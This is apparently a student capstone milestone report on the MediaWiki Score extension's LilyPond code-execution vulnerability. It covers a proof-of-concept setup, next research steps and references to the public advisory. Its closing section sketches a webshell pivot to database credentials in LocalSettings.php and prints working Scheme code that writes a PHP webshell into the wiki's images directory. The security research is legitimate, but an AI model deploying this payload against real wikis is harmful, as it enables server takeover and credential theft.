For this milestone, I should be performing further research into Score and its components. I should determine whether or not I want to attempt to work on patching LilyPond, or if I would be better off doing a comparison of Firejail and Shellbox. To this end, I should install MediaWiki with Score enabled, and perform a proof of concept attack for a demo. Then perform additional research into the previously stated options.

For more details, see [this tracking issue](https://github.com/keeperazra/Capstone/issues/1).  
For a current list of all open issues related to this milestone, see [this milestone](https://github.com/keeperazra/Capstone/milestone/1).  
To track all objectives and my prioritization, see [this project](https://github.com/keeperazra/Capstone/projects/1).

## Concluding statements
I have to admit that, at the moment, I am pessimistic of this project having substantive results. This is simply due to the fact that I have only really been able to spend a few hours per month on this project, rather than several hours per week. Some serious introspection is due here, but I will not trouble this document with further musings.

Regarding this first milestone, the objectives were relatively easy to complete. A simple setup of software I've done a thousand times (see [[MediaWiki Documentation]]), followed by utilizing a [public disclosure](https://phabricator.wikimedia.org/T257062) to put together a proof of concept exploitation. This is, unfortunately, nearly as far as I've managed to get.

For my proof of concept, I had hoped to identify exploits that work with both safemode enabled and disabled. However, it is unlikely that I would be able to discover these exploits on my own except in fully working with the source code to understand how safemode works. This is something I still hope to do. If however, it turns out to be impossible to do within the scope of the project, I also can likely reach out to the maintainers of the project who are aware of specific vulnerabilities that are not yet public. Either of these options is a goal for the next milestone. The issue will be left open until the objective is fully realized.

Regarding the "Identify next steps" task, I confess that the research concluded there is not what I had hoped for either (especially considering that my research on this objective boiled down to poking through a [GitHub mirror](https://github.com/lilypond/lilypond) of the source code and saying I can probably work with that instead of an actual writeup). However, I still remain optimistic that _attempting_ a patch is possible, even if the likelihood of completing that patch or submitting it for upstream review is low. To fail to so much as make the attempt would be akin to discarding the project itself.

## References
This is not a formatted list, and I'm not happy about it either.
* [Score extension Security Advisory](https://www.mediawiki.org/wiki/Extension:Score/2021_security_advisory).
* [LilyPond security disclosure](https://phabricator.wikimedia.org/T257062) on WikiMedia's phabricator instance.
* [LilyPond source code mirror](https://github.com/lilypond/lilypond) on GitHub.

## Theoretical attack vector
It may be possible, using the proof of concept exploit, to upload a webshell into a directory writable by the www-data user. In stock MediaWiki, this would most likely be the images folder. You can then access this webshell to pivot throughout the system, and possibly perform privilege escalation. An immediately plausible target from this point is the database user and password available through the LocalSettings.php file, which may provide many interesting secrets.

Proof of concept scheme code:
```scheme
(call-with-output-file "/srv/mediawiki/w/images/shell.php"
  (lambda (output-port)
    (display "<html><pre><?php system($_GET[\"stuff\"]); ?></pre></html>" output-port)))
```